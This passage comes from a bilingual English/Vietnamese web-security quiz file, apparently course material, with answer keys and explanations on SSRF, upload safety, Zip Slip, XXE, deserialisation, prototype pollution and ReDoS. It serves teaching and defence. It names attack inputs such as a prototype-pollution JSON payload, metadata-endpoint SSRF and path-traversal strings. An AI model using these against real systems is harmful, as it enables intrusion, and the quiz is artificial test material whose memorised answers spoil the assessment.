(100.64/10), IPv6 ULA (fc00::/7) và NAT64 (64:ff9b::/96) — VÀ kiểm InetAddress trước khi gọi JDK HttpClient vẫn để HttpClient phân giải DNS lần hai (cần danh sách trắng và/hoặc tường lửa/proxy egress). B là bẫy hấp dẫn nhất vì IMDSv2 và isSiteLocalAddress() nghe có vẻ đầy đủ nhưng thực tế bỏ hở cả dải IP lẫn DNS Rebinding. C coi nhẹ Blind SSRF và quên dải link-local/CGNAT/DNS Rebinding. D sai sự thật về cả mạng mặc định Docker Compose lẫn cơ chế IMDSv2."
          },
          {
            "question": "An Express avatar-upload endpoint uses <input accept=\"image/*\"> in Next.js, allows MIME image/* on the server, checks magic bytes with file-type, writes the raw uploaded bytes under public/uploads/<req.file.originalname>, and serves them from https://app.labflow.vn/uploads/... with X-Content-Type-Options: nosniff. Why is this still unsafe (CWE-434), and what is the production fix?|||Một tuyến tải ảnh đại diện bằng Express dùng <input accept=\"image/*\"> bên Next.js, phía server mở MIME image/*, kiểm magic bytes bằng file-type, lưu nguyên byte gốc vào public/uploads/<req.file.originalname> và phục vụ tại https://app.labflow.vn/uploads/... kèm X-Content-Type-Options: nosniff. Vì sao cách này vẫn mất an toàn (CWE-434), và cách vá chuẩn là gì?",
            "options": [
              "Checking magic bytes with file-type plus sending X-Content-Type-Options: nosniff already neutralizes SVG XSS, polyglot images, and pixel floods; simply replacing req.file.originalname with a random UUID while serving from app.labflow.vn completes the fix.|||Kiểm magic bytes bằng file-type kèm X-Content-Type-Options: nosniff đã vô hiệu SVG XSS, ảnh polyglot và bom điểm ảnh; chỉ cần đổi req.file.originalname sang UUID ngẫu nhiên và vẫn phục vụ từ app.labflow.vn là đã hoàn tất cách vá.",
              "Only Path Traversal in req.file.originalname is exploitable here; keeping image/* is safe because modern browsers treat image/svg+xml as a non-executable bitmap whenever X-Content-Type-Options: nosniff and a strict file-size cap are sent together.|||Chỉ Path Traversal ở req.file.originalname là khai thác được; giữ image/* vẫn an toàn vì trình duyệt hiện đại tự coi image/svg+xml là ảnh điểm ảnh không chạy mã hễ phản hồi đi kèm X-Content-Type-Options: nosniff và giới hạn dung lượng.",
              "Tightening <input accept=\"image/*\"> to <input accept=\".png,.jpg\"> in Next.js and adding a req.headers['content-length'] cap on Express is enough to block SVG uploads, polyglots, and decompression bombs without re-encoding images or separating origins.|||Chỉ cần siết <input accept=\"image/*\"> thành <input accept=\".png,.jpg\"> bên Next.js kèm chặn req.headers['content-length'] trên Express là ngăn gọn SVG, polyglot và bom giải nén mà không cần tái mã hoá ảnh hay tách sang tên miền khác.",
              "image/* allows SVG Stored XSS on app.labflow.vn (nosniff still runs server-labeled SVG), magic bytes miss polyglots and pixel floods, and originalname risks Path Traversal; allowlist PNG/JPEG/WebP, re-encode via Sharp with limitInputPixels to UUID keys on R2/S3, and serve from a cookieless domain.|||image/* hở SVG Stored XSS trên app.labflow.vn (nosniff vẫn chạy SVG do server gán), magic bytes lọt polyglot/bom điểm ảnh, còn originalname hở Path Traversal; hãy chỉ cho PNG/JPEG/WebP, tái mã hoá bằng Sharp + limitInputPixels sang khoá UUID trên R2/S3 và tách tên miền không cookie."
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "D is right (review Lesson 6.2): every layer in the broken endpoint leaves a real exploit path (CWE-434). (1) Allowing image/* permits image/svg+xml — SVG is an XML document that executes inline <script> when opened on https://app.labflow.vn/uploads/..., giving full Stored XSS on the app's own origin; X-Content-Type-Options: nosniff ONLY stops MIME sniffing and does NOT stop a file the server itself labels image/svg+xml! (2) Magic bytes (file-type) only verify the leading signature bytes — they do NOT stop polyglot files (polyglot = a single file valid under two formats at once, e.g., valid GIF89a header + embedded <script>...), Pixel Flood bombs (tiny valid PNG headers declaring gigantic width x height that explode RAM during decoding), or native metadata-parser RCE bugs (like GitLab + ExifTool CVE-2021-22205 / CVE-2021-22204). (3) Saving under req.file.originalname opens Path Traversal (../../), double extensions, and Unicode RTL spoofing (U+202E). Production defense: allowlist strict raster types (PNG/JPEG/WebP), check stream size + magic bytes + limitInputPixels, re-encode with Sharp to a fresh WebP/PNG (wiping polyglots and EXIF), store on R2/S3 under a server-generated UUID key, and serve from a separate cookieless domain (e.g., cdn-user-content.example.com) with server-decided Content-Type, nosniff, Content-Disposition: attachment (for downloads), and CSP: default-src 'none'; sandbox. A is the most tempting trap because developers often believe file-type + nosniff + UUID is the complete upload checklist, forgetting SVG XSS, polyglots, pixel floods, and same-origin isolation. B misunderstands nosniff completely. C trusts client-side <input accept> and Content-Length (both trivially forged by curl).|||D đúng (xem lại Bài 6.2): từng lớp trong tuyến bị lỗi đều để hở đường khai thác thật (CWE-434). (1) Cho phép image/* mở cửa cho image/svg+xml — SVG bản chất là tệp XML có thể chạy <script> khi mở trực tiếp tại https://app.labflow.vn/uploads/..., gây Stored XSS ngay trên origin của ứng dụng; X-Content-Type-Options: nosniff CHỈ tắt đoán kiểu MIME, KHÔNG ngăn trình duyệt chạy tệp mà chính server gán nhãn image/svg+xml! (2) Magic bytes (file-type) chỉ kiểm vài byte mở đầu — KHÔNG chặn được tệp polyglot (polyglot = một tệp hợp lệ đồng thời dưới hai định dạng, vd vừa mang đầu GIF89a vừa chứa <script>...), bom điểm ảnh Pixel Flood (tệp PNG nhỏ hợp lệ khai kích thước cực lớn làm tràn RAM khi giải mã) hay lỗi RCE ở bộ đọc metadata gốc (như GitLab + ExifTool CVE-2021-22205 / CVE-2021-22204). (3) Dùng req.file.originalname mở lỗ Path Traversal (../../), đuôi kép và giả mạo Unicode RTL (U+202E). Phòng thủ chuẩn production: danh sách trắng chặt ảnh raster (PNG/JPEG/WebP), kiểm kích thước theo luồng + magic bytes + limitInputPixels, tái mã hoá bằng Sharp sang WebP/PNG mới (xoá sạch polyglot và EXIF), lưu trên R2/S3 dưới khoá UUID do server sinh, và phục vụ từ tên miền riêng không cookie (vd cdn-user-content.example.com) kèm Content-Type do server chốt, nosniff, Content-Disposition: attachment (khi tải về) và CSP: default-src 'none'; sandbox. A là bẫy hấp dẫn nhất vì lập trình viên rất hay tưởng file-type + nosniff + UUID là trọn bộ, quên mất SVG XSS, polyglot, bom điểm ảnh và tách tên miền. B hiểu sai hoàn toàn tác dụng của nosniff. C tin vào <input accept> phía client và header Content-Length (đều giả dễ dàng bằng curl)."
          },
          {
            "question": "Modeled on an illustrative case from internal student-project bug logs (reproduced on a MinIO lab, 14/11/2026 — not a public incident), an API issues Cloudflare R2 presigned PUT URLs by signing req.body.contentType directly (assuming R2 enforces S3's content-length-range policy), validates POST /upload/complete using only regex /^video\\// on the client-supplied key (leaving rejected oversized objects in the bucket), and runs an archive helper calling path.join(extractDir, entry.name). Which fix covers ALL four defects?|||Dựa trên ví dụ minh hoạ từ nhật ký lỗi nội bộ của một dự án sinh viên (tái hiện trên MinIO lab ngày 14/11/2026, không phải sự cố công khai), một API cấp Presigned PUT URL lên Cloudflare R2 bằng cách ký nguyên req.body.contentType (tưởng R2 tự ép chính sách content-length-range như S3), tuyến POST /upload/complete chỉ kiểm regex /^video\\// trên key do client gửi (và để mặc object quá cỡ nằm lại trong bucket), kèm hàm giải nén ZIP gọi path.join(extractDir, entry.name). Phương án vá nào xử lý ĐỦ cả bốn lỗi?",
            "options": [
              "Attach AWS S3's content-length-range policy to the R2 presigned PUT URL so Cloudflare rejects oversized objects before storage, keep signing req.body.contentType while hiding HTML files in the UI, and sanitize ZIP paths with entry.name.replace('../', '').|||Gắn chính sách content-length-range của AWS S3 vào Presigned PUT của R2 để Cloudflare chặn tệp quá cỡ trước khi lưu, tiếp tục ký req.body.contentType miễn UI ẩn tệp HTML, và làm sạch đường dẫn ZIP bằng entry.name.replace('../', '').",
              "Downgrade HTML/SVG/JS/XML to application/octet-stream via safePresignContentType() on a short-TTL server key; enforce keyBelongsToUser + HeadObject + DeleteObject in /complete (and cron); for ZIPs verify resolved target.startsWith(extractDir + path.sep) and block symlinks.|||Hạ HTML/SVG/JS/XML về application/octet-stream qua safePresignContentType() với khoá server TTL ngắn; kiểm keyBelongsToUser + HeadObject + DeleteObject trong /complete (và cron); khi giải nén ZIP chuẩn hoá đường dẫn kiểm target.startsWith(extractDir + path.sep) và chặn symlink.",
              "Enforce keyBelongsToUser only inside the background cleanup cron (keeping /complete regex-only), trust the client's reported fileSize during presign so HeadObject calls are avoided, and keep path.join(extractDir, entry.name) once ZIP magic bytes pass.|||Chỉ kiểm keyBelongsToUser trong cron dọn nền (giữ regex ở /complete), tin trường fileSize client khai lúc xin presign để khỏi gọi HeadObject, và giữ nguyên path.join(extractDir, entry.name) miễn tệp ZIP đã vượt qua bước kiểm magic bytes.",
              "Keep signing client-supplied Content-Type on R2 presigned URLs because Cloudflare R2 rewrites text/html and image/svg+xml objects to text/plain on download, and tighten the /complete regex to /^video\\/[a-z0-9-]+\\.mp4$/ to prevent cross-user key abuse.|||Tiếp tục ký Content-Type client gửi lên R2 vì Cloudflare R2 tự đổi text/html và image/svg+xml sang text/plain khi tải về, đồng thời siết regex ở /complete thành /^video\\/[a-z0-9-]+\\.mp4$/ để chặn chiếm dụng khoá của người khác."
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "B is right (review Lesson 6.2): every detail matches the illustrative 14/11/2026 internal student-project fix. (1) Never sign client-chosen Content-Type directly: pass every upload route through a single centralized safePresignContentType() that downgrades active types (HTML/SVG/JS/XML, checked by BOTH MIME and file extension) to application/octet-stream on a short-TTL (5–15 min) server-generated key (if the attacker tampers with the PUT Content-Type header, R2/S3 rejects it with 403 SignatureDoesNotMatch). (2) AWS S3 Presigned POST supports a content-length-range policy, whereas Cloudflare R2 Presigned PUT does NOT enforce it — so /complete MUST query HeadObject to inspect the real stored size and call DeleteObject immediately if oversized (preventing orphaned storage exhaustion). (3) Checking only a regex like /^video\\// lets an attacker submit ANOTHER user's key to /complete (IDOR/BOLA), causing expiry/cleanup crons to delete someone else's object — enforce keyBelongsToUser (403 KEY_NOT_OWNED) in /complete AND re-verify ownership in the cleanup cron. (4) path.join(extractDir, entry.name) without canonical prefix checks is classic Zip Slip (CWE-22, disclosed 2018): resolve with path.resolve(extractDir, entry.name), verify target.startsWith(path.resolve(extractDir) + path.sep), reject symlinks, and cap entry count + total decompressed bytes. A is the most tempting trap because developers often assume R2 supports S3 Presigned POST's content-length-range, and replace('../', '') is trivially bypassed by ....//. C leaves /complete open to IDOR and trusts client-reported fileSize (and Zip Slip happens inside valid ZIPs!). D invents a nonexistent R2 auto-rewrite and forgets that another user's video key ALSO matches /^video\\/[a-z0-9-]+\\.mp4$/.|||B đúng (xem lại Bài 6.2): từng ý khớp chặt ví dụ minh hoạ từ nhật ký nội bộ ngày 14/11/2026. (1) Không bao giờ ký thẳng Content-Type do client chọn: mọi đường tải lên đều phải đi qua chốt tập trung safePresignContentType() hạ các kiểu chủ động (HTML/SVG/JS/XML, kiểm CẢ MIME lẫn đuôi tệp) xuống application/octet-stream trên khoá do server sinh với TTL ngắn (5–15 phút; nếu kẻ xấu sửa header Content-Type lúc PUT thì R2/S3 trả 403 ngay). (2) Chính sách content-length-range chỉ có ở AWS S3 Presigned POST, còn Presigned PUT trên Cloudflare R2 KHÔNG cưỡng chế — nên ở /complete bắt buộc gọi HeadObject kiểm kích thước thật và gọi DeleteObject ngay nếu quá cỡ (tránh rác phình bucket vĩnh viễn). (3) Chỉ kiểm regex /^video\\// cho phép kẻ xấu nộp key của người khác vào /complete (IDOR/BOLA) rồi để cron dọn hàng hết hạn xoá nhầm tệp nạn nhân — phải kiểm keyBelongsToUser (403 KEY_NOT_OWNED) ngay ở /complete VÀ kiểm lại ở cron. (4) Gọi path.join(extractDir, entry.name) không kiểm tiền tố sau chuẩn hoá là lỗ Zip Slip kinh điển (CWE-22, công bố 2018): phải dùng path.resolve, kiểm target.startsWith(path.resolve(extractDir) + path.sep), chặn symlink và giới hạn số tệp + tổng dung lượng giải nén. A là bẫy hấp dẫn nhất vì nhiều người tưởng R2 dùng được content-length-range của S3, còn replace('../', '') bị vượt dễ dàng bằng ....//. C bỏ hở IDOR ở /complete, tin fileSize client khai và quên rằng Zip Slip xảy ra ngay trong tệp ZIP hợp lệ! D bịa cơ chế R2 tự đổi Content-Type và quên rằng key video của người khác CŨNG khớp regex /^video\\/[a-z0-9-]+\\.mp4$/."
          },
          {
            "question": "A team claims their stack has no XML or deserialisation attack surface because: (1) their Node.js REST API only accepts JSON, except an .xlsx/.svg import route that strips \"file://\" and \"/etc/passwd\" via regex before XML parsing; (2) their companion Spring Boot 3.0.x service parses user YAML with default new Yaml().load(input); and (3) a Base64-encoded cookie DTO is read with Jackson enableDefaultTyping(). Which evaluation is ACCURATE?|||Một nhóm khẳng định hệ thống không có bề mặt tấn công XML hay deserialisation vì: (1) REST API Node.js chỉ nhận JSON, trừ tuyến nhập .xlsx/.svg có dùng regex xoá chuỗi \"file://\" và \"/etc/passwd\" trước khi parse XML; (2) service Spring Boot 3.0.x đi kèm đọc YAML người dùng bằng new Yaml().load(input) mặc định; và (3) một cookie DTO mã hoá Base64 được đọc bằng Jackson enableDefaultTyping(). Đánh giá nào CHÍNH XÁC?",
            "options": [
              "All three are vulnerable: .svg/.xlsx contain XML (XXE CWE-611 / XML Bomb) and regex misses HTTP SSRF — disable DTDs in the parser; Spring Boot 3.0.x still shipped SnakeYAML 1.33 (CVE-2022-1471) and Base64 gives zero integrity — use SafeConstructor, drop enableDefaultTyping(), and HMAC-sign client state.|||Cả ba đều hở: .svg/.xlsx chứa XML (XXE CWE-611 / XML Bomb) và regex lọt SSRF HTTP — phải tắt DTD ở parser; Spring Boot 3.0.x vẫn dùng SnakeYAML 1.33 (CVE-2022-1471), còn Base64 không bảo vệ toàn vẹn — dùng SafeConstructor, bỏ enableDefaultTyping() và ký HMAC.",
              "Only (3) is actually exploitable: stripping \"file://\" and \"/etc/passwd\" neutralizes XXE inside .xlsx/.svg imports, and moving to Spring Boot 3.0.x already upgraded SnakeYAML to 2.x with SafeConstructor enabled by default for new Yaml().load(input).|||Chỉ (3) mới khai thác được: xoá \"file://\" và \"/etc/passwd\" đã vô hiệu XXE ở tuyến nhập .xlsx/.svg, còn lên Spring Boot 3.0.x đã tự nâng SnakeYAML lên bản 2.x bật sẵn SafeConstructor mặc định cho mọi lời gọi new Yaml().load(input).",
              "None of the three allow code execution: OOXML files inside .xlsx reject DOCTYPE entities automatically, SnakeYAML only instantiates String/Map/List types, and Base64-encoding the cookie prevents attackers from tampering with Jackson class tags.|||Không mục nào trong ba mục dẫn tới thực thi mã: tệp OOXML trong .xlsx tự từ chối thực thể DOCTYPE, SnakeYAML chỉ tạo kiểu String/Map/List, còn mã hoá Base64 cho cookie ngăn kẻ tấn công sửa thẻ tên lớp của Jackson.",
              "Node's fast-xml-parser requires a regex filter for \"http://169.254.169.254\" because fast-xml-parser fetches external DTDs by default, whereas Java's DocumentBuilderFactory already disables DOCTYPE declarations and external entities out of the box.|||fast-xml-parser bên Node.js bắt buộc thêm regex chặn \"http://169.254.169.254\" vì thư viện này mặc định tải DTD từ ngoài, trong khi DocumentBuilderFactory của Java vốn tắt sẵn khai báo DOCTYPE và thực thể ngoài ngay theo mặc định."
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "A is right (review Lesson 6.3): all three items represent textbook Lesson 6.3 flaws. (1) \"Hidden XML\" lives inside .svg (XML directly) and .xlsx/.docx/.pptx (OOXML ZIP archives containing XML — exploited in Apache POI CVE-2014-3529). Filtering \"file://\" with regex fails against XXE-to-SSRF (http://169.254.169.254/...), parameter entities, and Billion Laughs XML Bombs (CWE-776). Always disable DTDs/external entities inside the parser itself (disallow-doctype-decl=true on Java DocumentBuilderFactory; noent: false / dtdload: false on libxmljs; processEntities: false on fast-xml-parser to prevent entity expansion bombs, plus AWS IMDSv2 as defense in depth). (2) SnakeYAML 1.x's default Constructor instantiates arbitrary Java classes from YAML tags (CVE-2022-1471) — crucially, Spring Boot 3.0.x STILL shipped SnakeYAML 1.33 (only Spring Boot 3.1+ moved to SnakeYAML 2.x), and untrusted YAML should always use SafeConstructor (SnakeYAML mode that builds only basic String/Map/List data types and blocks arbitrary Java classes) + LoaderOptions (or js-yaml v4 JSON_SCHEMA in Node.js). (3) Base64 is reversible encoding, NOT encryption or tamper protection — passing an attacker-controlled cookie into Jackson enableDefaultTyping() (or Java ObjectInputStream / XStream as in Struts 2 CVE-2017-9805) opens Insecure Deserialisation RCE (CWE-502, A08:2025). Fix: use plain JSON without polymorphic typing, enforce ObjectInputFilter (Java's allowlist, depth, and size filter restricting which classes ObjectInputStream may deserialize) where legacy Java serialization is required, and sign client-stored data with HMAC-SHA256 verified via timingSafeEqual. B is the most tempting trap because developers often assume \"Spring Boot 3\" means SnakeYAML 2.x across all 3.x releases (forgetting 3.0.x still uses 1.33) and overestimate regex filtering for XXE. C gets every mechanism wrong (OOXML CAN hold DOCTYPE, SnakeYAML 1.x CAN instantiate gadgets, Base64 offers zero integrity). D flips Node's fast-xml-parser (which does NOT fetch external entities, though processEntities: false prevents entity bombs) and Java's DocumentBuilderFactory (which does NOT disallow DOCTYPE by default).|||A đúng (xem lại Bài 6.3): cả ba điểm đều là lỗ hổng cốt lõi của Bài 6.3. (1) \"XML ẩn\" nằm ngay trong .svg (là tệp XML) và .xlsx/.docx/.pptx (tệp ZIP OOXML chứa các tệp XML bên trong — từng dính lỗ Apache POI CVE-2014-3529). Dùng regex xoá \"file://\" hoàn toàn bất lực trước XXE-to-SSRF (http://169.254.169.254/...), parameter entity và bom thực thể Billion Laughs (CWE-776). Luôn tắt DTD/thực thể ngoài trực tiếp ở parser (disallow-doctype-decl=true trên Java DocumentBuilderFactory; noent: false / dtdload: false trên libxmljs; processEntities: false trên fast-xml-parser để tránh bom thực thể, kèm IMDSv2 làm phòng thủ chiều sâu). (2) Constructor mặc định của SnakeYAML 1.x cho phép khởi tạo class Java tuỳ ý qua thẻ YAML (CVE-2022-1471) — lưu ý quan trọng là Spring Boot 3.0.x VẪN đóng gói SnakeYAML 1.33 (từ Spring Boot 3.1+ mới lên SnakeYAML 2.x), và với YAML từ nguồn lạ luôn phải dùng SafeConstructor (chế độ của SnakeYAML chỉ dựng kiểu dữ liệu cơ bản String/Map/List, chặn khởi tạo class Java tuỳ ý) + LoaderOptions (hoặc js-yaml v4 JSON_SCHEMA bên Node.js). (3) Base64 chỉ là mã hoá biểu diễn có thể giải ngược trong một giây, KHÔNG phải chữ ký toàn vẹn — đẩy cookie kẻ xấu sửa được vào Jackson enableDefaultTyping() (hay ObjectInputStream / XStream như Struts 2 CVE-2017-9805) mở lỗ RCE giải tuần tự hoá (CWE-502, A08:2025). Hãy dùng JSON thuần không bật polymorphic typing, dùng ObjectInputFilter (bộ lọc danh sách trắng lớp, độ sâu và kích thước giới hạn class được phép giải tuần tự hoá trong ObjectInputStream của Java) nếu bắt buộc giữ serialization cũ, và ký HMAC-SHA256 so bằng timingSafeEqual cho dữ liệu đặt ở client. B là bẫy hấp dẫn nhất vì nhiều người tưởng hễ \"Spring Boot 3\" là đã lên SnakeYAML 2.x (quên bản 3.0.x vẫn là 1.33) và quá tin regex lọc XXE. C sai cả ba cơ chế. D đảo ngược hoàn toàn hành vi của fast-xml-parser (vốn không nạp thực thể ngoài, chỉ cần processEntities: false chống bom) với Java DocumentBuilderFactory (mặc định không tắt DOCTYPE)."
          },
          {
            "question": "An Express route parses req.body with JSON.parse(rawBody) and calls a recursive deepMerge(prefs, body) that guards ONLY with if (key === '__proto__') continue;. Elsewhere in the same Node.js process, a middleware checks if (req.user.isAdmin) and a worker runs child_process.spawn('convert', args, {}) without setting shell or env. Which statement is ACCURATE?|||Một tuyến Express phân tích req.body bằng JSON.parse(rawBody) rồi gọi hàm đệ quy deepMerge(prefs, body) có duy nhất chốt chặn if (key === '__proto__') continue;. Ở nơi khác trong cùng tiến trình Node.js, một middleware kiểm if (req.user.isAdmin) và một worker chạy child_process.spawn('convert', args, {}) mà không gán tường minh shell hay env. Nhận định nào dưới đây CHÍNH XÁC?",
            "options": [
              "JSON.parse() automatically strips \"__proto__\" and \"constructor\" keys while building plain objects, so deepMerge() can only trigger Prototype Pollution when untrusted data enters through URL query parsers rather than JSON request bodies.|||JSON.parse() tự động loại bỏ các khoá \"__proto__\" và \"constructor\" khi dựng object thường, nên deepMerge() chỉ gây Prototype Pollution khi dữ liệu lạ đi qua bộ phân tích query URL chứ không bao giờ từ thân JSON.",
              "Running Node.js with the --disable-proto=throw CLI flag alone closes every Prototype Pollution path inside deepMerge(), so you do not need to reject \"constructor\" or \"prototype\" keys or switch dictionaries to Object.create(null).|||Chỉ cần khởi chạy Node.js với cờ --disable-proto=throw là đóng kín mọi đường Prototype Pollution trong deepMerge(), nên không cần chặn thêm khoá \"constructor\" hay \"prototype\" hay đổi bảng tra sang Object.create(null).",
              "Still exploitable (CWE-1321): {\"constructor\":{\"prototype\":{\"isAdmin\":true}}} bypasses the __proto__-only guard to flip req.user.isAdmin and can hit child_process options (shell / env NODE_OPTIONS); block __proto__, constructor & prototype with Object.hasOwn() and Object.create(null).|||Vẫn hở (CWE-1321): {\"constructor\":{\"prototype\":{\"isAdmin\":true}}} vượt chốt chỉ chặn __proto__ làm lật req.user.isAdmin và còn kích gadget child_process (shell / env NODE_OPTIONS); hãy chặn cả __proto__, constructor, prototype kèm Object.hasOwn() và Object.create(null).",
              "Prototype Pollution in Node.js only mutates objects created inside the single HTTP request that carried the malicious JSON payload, so other concurrent users' req.user objects and background workers in the same process stay completely isolated.|||Prototype Pollution trong Node.js chỉ làm biến đổi các đối tượng nằm trong đúng một HTTP request gửi JSON độc đó, nên req.user của các người dùng song song khác và các worker nền trong cùng tiến trình hoàn toàn cô lập."
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "C is right (review Lesson 6.3): this is the exact Prototype Pollution failure mode from Lesson 6.3 (CWE-1321). (1) Unlike a JS object literal { __proto__: ... }, JSON.parse('{\"__proto__\":...}') creates \"__proto__\" and \"constructor\" as normal own enumerable properties — and blocking only \"__proto__\" fails immediately against {\"constructor\":{\"prototype\":{\"isAdmin\":true}}} (the vector behind Lodash defaultsDeep CVE-2019-10744), because every plain object inherits target.constructor (Object), whose .prototype IS Object.prototype! (2) Because Object.prototype is shared across the ENTIRE Node.js process (not per request), polluting it flips {}.isAdmin to true on every user object lacking an own isAdmin property — AND uninitialized option keys on gadgets (gadget = existing library/runtime code that reads an unset option property and accidentally inherits the polluted value from Object.prototype) like child_process (options.shell and options.env carrying NODE_OPTIONS for child processes, the pattern behind Elastic Kibana CVE-2019-7609) can escalate Prototype Pollution into RCE. (3) Defense in depth: reject ALL three keys (__proto__, constructor, prototype) in a Set on every merge/path segment, traverse only own properties with Object.hasOwn(), build dynamic dictionaries with Object.create(null) (a prototype-less object that does not inherit from Object.prototype) or Map, enforce strict schemas (e.g., Zod .strict()), and optionally add --disable-proto=throw as an extra layer. B is the most tempting trap because --disable-proto=throw DOES block Object.prototype.__proto__ access, yet it does NOT stop the constructor.prototype chain! A wrongly thinks JSON.parse() strips dangerous keys (it preserves them as own keys!). D misunderstands JS prototype scope — Object.prototype is global to the V8 realm/process.|||C đúng (xem lại Bài 6.3): đây là đúng kịch bản thất thủ Prototype Pollution của Bài 6.3 (CWE-1321). (1) Khác với object literal { __proto__: ... }, JSON.parse('{\"__proto__\":...}') tạo ra \"__proto__\" và \"constructor\" như các khoá sở hữu đếm được bình thường — và chỉ chặn mỗi \"__proto__\" lập tức bị vượt bởi {\"constructor\":{\"prototype\":{\"isAdmin\":true}}} (đúng hướng khai thác của Lodash defaultsDeep CVE-2019-10744), vì mọi object thường đều kế thừa target.constructor (chính là Object) mà .prototype của nó chính là Object.prototype! (2) Vì Object.prototype dùng chung cho TOÀN BỘ tiến trình Node.js (chứ không theo từng request), làm bẩn nó khiến {}.isAdmin trở thành true trên mọi đối tượng thiếu thuộc tính riêng isAdmin — ĐỒNG THỜI các khoá tuỳ chọn để trống trên gadget (gadget = đoạn mã có sẵn trong thư viện/runtime đọc thuộc tính chưa gán nên vô tình kế thừa giá trị bẩn từ Object.prototype) như child_process (options.shell và options.env chứa NODE_OPTIONS cho tiến trình con, giống kiểu Elastic Kibana CVE-2019-7609) có thể leo thang thành RCE. (3) Phòng thủ chuẩn: chặn đủ cả ba khoá (__proto__, constructor, prototype) trong một Set ở mọi chặng merge/path, chỉ duyệt thuộc tính riêng bằng Object.hasOwn(), dựng bảng tra động bằng Object.create(null) (object rỗng không có prototype nên không kế thừa Object.prototype) hoặc Map, kiểm lược đồ chặt (vd Zod .strict()) và dùng --disable-proto=throw như lớp phụ trợ. B là bẫy hấp dẫn nhất vì --disable-proto=throw ĐÚNG là chặn truy cập Object.prototype.__proto__, nhưng KHÔNG chặn được chuỗi constructor.prototype! A nhầm rằng JSON.parse() tự xoá khoá nguy hiểm. D hiểu sai phạm vi — Object.prototype có hiệu lực toàn cục trong tiến trình V8."
          },
          {
            "question": "A registration route validates req.body.username against /^([a-zA-Z0-9]+)+$/ with no prior length cap. After a 30-character string ending in \"!\" freezes the API for every user, Dev 1 wraps regex.test(input) in Promise.race([runRegex(input), timeout(100)]) using setTimeout, while Dev 2 proposes moving validation to Spring Boot (Java) because \"Java is multithreaded, so ReDoS cannot take down the server.\" Which assessment is CORRECT?|||Một tuyến đăng ký kiểm req.body.username bằng /^([a-zA-Z0-9]+)+$/ mà không chặn độ dài trước. Sau khi một chuỗi 30 ký tự kết thúc bằng dấu \"!\" làm đóng băng API với mọi người dùng, Dev 1 bọc regex.test(input) trong Promise.race([runRegex(input), timeout(100)]) dùng setTimeout, còn Dev 2 đề xuất chuyển sang Spring Boot (Java) vì \"Java chạy đa luồng nên ReDoS không thể làm sập server\". Đánh giá nào dưới đây ĐÚNG?",
            "options": [
              "Dev 1's Promise.race + setTimeout cleanly aborts any backtracking regex taking over 100 ms on Node.js so other requests stay responsive, whereas Dev 2 is wrong because Java's regex engine runs on a single event loop just like V8.|||Promise.race + setTimeout của Dev 1 sẽ huỷ gọn mọi regex quay lui chạy quá 100 ms trên Node.js để các request khác vẫn thông suốt, còn Dev 2 sai vì bộ máy regex của Java cũng chạy trên một Event Loop đơn luồng giống V8.",
              "Both fixes fail (CWE-1333): synchronous V8 backtracking blocks Node's Event Loop so setTimeout cannot fire, and Java's Pattern is ALSO a backtracking NFA that fills Tomcat's 200-thread pool; cap length first and use linear regex/possessive ++ or RE2/re2j.|||Cả hai đều hỏng (CWE-1333): quay lui đồng bộ trên V8 treo Event Loop nên setTimeout không chen vào được, còn Pattern của Java CŨNG là NFA quay lui làm đầy 200 luồng Tomcat; hãy chặn độ dài trước rồi dùng regex tuyến tính/++ hoặc RE2/re2j.",
              "Dev 1's Promise.race fails in Node.js, yet Dev 2 is right: Spring Boot's Tomcat spawns an unlimited number of worker threads and java.util.regex.Pattern uses a linear-time DFA engine like Google RE2, making Java immune to ReDoS.|||Promise.race của Dev 1 hỏng trên Node.js, nhưng Dev 2 đúng: Tomcat của Spring Boot tạo số luồng xử lý không giới hạn và java.util.regex.Pattern dùng bộ máy DFA tuyến tính như Google RE2 nên Java miễn nhiễm hoàn toàn với ReDoS.",
              "Nested quantifiers like ([a-zA-Z0-9]+)+$ only trigger noticeable CPU spikes on inputs longer than 10 KB; adding an IP-based rate limit of 60 requests per minute on Nginx stops ReDoS cleanly without rewriting the regular expression.|||Lượng từ lồng nhau như ([a-zA-Z0-9]+)+$ chỉ gây tăng CPU đáng kể khi chuỗi dài trên 10 KB; chỉ cần đặt rate limit 60 request/phút theo IP trên Nginx là chặn gọn ReDoS mà không cần sửa lại biểu thức chính quy."
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "B is right (review Lesson 6.4): this captures the heart of Lesson 6.4 (CWE-1333 — the same backtracking class behind Stack Overflow's 20/07/2016 outage, Cloudflare WAF's 02/07/2019 outage, and npm semver CVE-2022-25883). (1) Nested quantifiers like ([a-zA-Z0-9]+)+$ trigger exponential O(2^n) NFA backtracking (NFA backtracking = regex engines that try branches and rewind step-by-step on mismatch, blowing up when multiple splits can match the same characters) on a ~30-character mismatch (\"aaa...!\") in V8, pinning Node's single Event Loop at 100% CPU. (2) Wrapping synchronous regex.test() in Promise.race + setTimeout(100) NEVER aborts it, because the timer callback sits in the event queue waiting for the same blocked Event Loop! (To truly time-bound an untrusted regex in Node, you would need a separate worker_threads worker calling worker.terminate() — far better to fix the regex.) (3) Moving to Spring Boot does NOT magically remove ReDoS: java.util.regex.Pattern is ALSO a backtracking NFA, and Tomcat's default thread pool is bounded (default 200 threads), so a few hundred tiny requests saturate every thread and knock out the whole service. Fix: check input length BEFORE running regex (str.length <= max / @Size), rewrite to a linear regex with no ambiguous nesting (^[a-zA-Z0-9]+$, or Java possessive quantifier ++ like ^([a-zA-Z0-9]++)+$ where ++ locks matched characters and forbids backtracking), or use a guaranteed linear engine (re2 in Node — noting it drops backreferences/lookaround — or re2j in Java, which avoid backtracking like a single-pass DFA). A is the most tempting trap for Node.js developers who think Promise.race cancels synchronous CPU work. C falsely claims Java's Pattern is a linear DFA (single-pass non-backtracking automaton) and Tomcat has unlimited threads. D misses the exponential math: ~30 bytes (not 10 KB) is enough, and even 1 request/second under a 60 req/min rate limit still freezes the server!|||B đúng (xem lại Bài 6.4): đây là cốt lõi của Bài 6.4 (CWE-1333 — cùng họ quay lui từng gây sập Stack Overflow 20/07/2016, Cloudflare WAF 02/07/2019 và gói npm semver CVE-2022-25883). (1) Lượng từ lồng nhau như ([a-zA-Z0-9]+)+$ kích hoạt quay lui NFA hàm mũ O(2^n) (NFA backtracking = bộ máy regex thử từng nhánh rồi lùi lại thử nhánh khác khi không khớp, bùng nổ khi cùng một chuỗi có quá nhiều cách chia nhóm) chỉ với 